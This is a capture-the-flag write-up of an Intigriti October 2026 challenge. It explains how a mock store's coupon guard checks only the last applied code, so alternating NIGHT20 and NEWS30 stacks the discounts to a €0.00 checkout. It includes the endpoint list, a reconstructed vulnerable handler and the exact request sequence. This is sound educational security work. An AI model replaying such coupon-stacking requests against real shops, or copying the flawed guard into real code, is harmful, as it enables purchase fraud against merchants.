fetched 2026-12-07 by the stack library lane, public source, no request to a target host (recorded in `_knowledge/sources/SOURCES.md`, S39)

committed 2026-12-07 (fetch time not recorded; the date is the file's first commit)

[1] Intigriti October 2026 — the coupon guard that only looked at the last row — selim-celebi.github.io
https://selim-celebi.github.io/intigriti-1026-writeup/

Intigriti October 2026 — the coupon guard that only looked at the last row

# Four coupons, one barrel of candy, €0.00

The shop knew a code must not be reused. It just forgot to look past the last one — and 20 + 30 + 20 + 30 is exactly 100 %.

## The board

Halloween Store hands you €66.00 of store credit and puts one item behind a wall: The Midnight Collection at €666.00. Checkout is refused while the basket total exceeds your credit, so the only way through is a ≥ 90 % discount. Two coupon codes exist on the page:

| Code | Discount | Condition |
| --- | --- | --- |
| `NIGHT20` | 20 % | Basket must contain The Midnight Collection |
| `NEWS30` | 30 % | Subscribe to the newsletter (any address) |

Applied once each, they take €666.00 down to €333.00 — half price, still five times over budget. The two percentages only add up to 50 %, so the puzzle cannot be a discount-percentage problem. It has to be a how many times can I apply this problem.

## Reading the client

The store is a thin client (`/static/js/app.js`, 202 lines) over a handful of JSON endpoints. Nothing is hidden: the cart model in the API response already describes the whole attack surface.

```
GET  /api/session          # {credit: 6600}
GET  /api/products         # 6 products, midnight-vault = 66600
GET  /api/cart             # items, subtotal, discount, total, promotions[]
POST /api/cart/items       # {productId}
POST /api/cart/coupon      # {code}  ← the interesting one
POST /api/cart/coupon/remove
POST /api/newsletter       # {email} → {code: "NEWS30"}
POST /api/checkout         # {} → receipt {paid, credit, flag?}
```

One detail mattered more than the rest: each promotion in `promotions[]` carries a `count` field, and the cart template renders it as `× N`. A shop that will never apply the same code twice has no reason to model a count.

 The red herring. The cart footnote says “Codes are case-insensitive and can be removed before checkout.” That sentence sent me into case variants — `night20`, `Night20`, full-width characters — and they do work. They also turned out to be entirely unnecessary: the same code in the same case is accepted as soon as a different code sits between the two attempts. The footnote describes a real property of the lookup and points at the wrong bug. 

## Mapping the guard

Applying a code twice in a row is correctly refused — `409 coupon_already_applied` — and so is an adjacent replay in another case. That looks solid until something else is applied in between:

| Sequence (fresh session each) | Responses | Final total | Discount rows |
| --- | --- | --- | --- |
| `NIGHT20, NIGHT20` | 200, 409 | €532.80 | NIGHT20 ×1 |
| `NIGHT20, night20` | 200, 409 | €532.80 | NIGHT20 ×1 |
| `night20, NIGHT20` | 200, 409 | €532.80 | NIGHT20 ×1 |
| `NEWS30, news30` | 200, 409 | €466.20 | NEWS30 ×1 |
| `NIGHT20, NEWS30, NIGHT20` | 200, 200, 200 | €199.80 | NIGHT20 ×2, NEWS30 ×1 |
| `NIGHT20, NEWS30, NIGHT20, NEWS30` | 200, 200, 200, 200 | €0.00 | NIGHT20 ×2, NEWS30 ×2 |
| `NIGHT20, NIGHT20, night20` | 200, 409, 409 | €532.80 | NIGHT20 ×1 |

Rows 2 and 3 differ only in casing and both fail. Row 5 succeeds on the third call — identical case to the first — because a different code is now the last one applied. Row 7 shows the replay failing again when nothing separates the two attempts. The guard is not testing “has this code been applied”; it is testing “is this the code I applied last”.

## Root cause

The guard never answers “was this campaign used before?” — only “is it the one I used last?”

Reconstructed server logic, matching every observation above:

```
# POST /api/cart/coupon
code = body["code"].strip()
promo = PROMOTIONS.get(code.upper())               # case-insensitive lookup
if not promo: return 400 "invalid_coupon"
if promo.restricted and not cart.has("midnight-vault"): return 400 "coupon_restricted"
if promo.newsletter_only and not session.newsletter:    return 400 "newsletter_required"

last = cart.promotions[-1] if cart.promotions else None
if last and last["code"].lower() == code.lower():
    return 409 "coupon_already_applied"        # ← /!\ scoped to the last entry

cart.promotions.append({"code": code.upper(), "percent": promo.percent, "count": 1})
# an identical canonical code finds the existing row: count += 1,
# and the full percentage is added to the discount again
```

The guard is not wrong about how to compare — it lowercases both sides and it does fire on adjacent replays. It is wrong about where to look. Three lines of state, one index, one gap.

## The run

Four requests in the right order, no tooling beyond devtools:

```
POST /api/cart/items   {"productId":"midnight-vault"}     → €666.00
POST /api/newsletter   {"email":"researcher@example.com"} → NEWS30 unlocked

POST /api/cart/coupon  {"code":"NIGHT20"}   200  −€133.20 → €532.80
POST /api/cart/coupon  {"code":"NEWS30"}    200  −€199.80 → €333.00
POST /api/cart/coupon  {"code":"NIGHT20"}   200  −€133.20 → €199.80  (×2)
POST /api/cart/coupon  {"code":"NEWS30"}    200  −€199.80 → €0.00   (×2)
POST /api/checkout     {}                   200  paid €0.00, flag returned
```

![Order confirmation showing €0.00 paid and the flag](<embedded image data removed>